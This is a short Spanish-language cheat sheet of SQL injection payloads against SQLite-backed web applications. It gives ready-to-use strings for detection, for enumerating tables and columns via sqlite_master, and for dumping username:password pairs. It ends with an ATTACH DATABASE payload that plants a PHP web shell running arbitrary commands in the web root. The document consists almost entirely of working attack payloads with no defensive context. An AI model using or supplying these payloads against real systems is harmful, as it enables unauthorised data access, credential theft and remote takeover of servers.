

# SQLite SQL Injection

> ⚠️ SQLite es file-based, no tiene usuarios ni privilegios.
> No tiene funciones de sleep nativas.

## Detección

| Comilla simple | `'` |
| OR verdadero | `' OR 1=1-- -` |
| Versión | `' UNION SELECT NULL,sqlite_version(),NULL-- -` |

## Enumeración de tablas

| Listar tablas | `' UNION SELECT NULL,GROUP_CONCAT(name),NULL FROM sqlite_master WHERE type='table'-- -` |
| Con SQL de creación | `' UNION SELECT NULL,GROUP_CONCAT(sql),NULL FROM sqlite_master-- -` |

## Enumeración de columnas

| Ver estructura | `' UNION SELECT NULL,sql,NULL FROM sqlite_master WHERE name='TABLE_NAME'-- -` |

## Extracción de datos

| GROUP_CONCAT | `' UNION SELECT NULL,GROUP_CONCAT(username||':'||password),NULL FROM users-- -` |

## RCE (ATTACH DATABASE)

| Webshell | `'; ATTACH DATABASE '/var/www/html/shell.php' AS shell; CREATE TABLE shell.pwn (data text); INSERT INTO shell.pwn VALUES ('<?php system($_GET["cmd"]); ?>');-- -` |
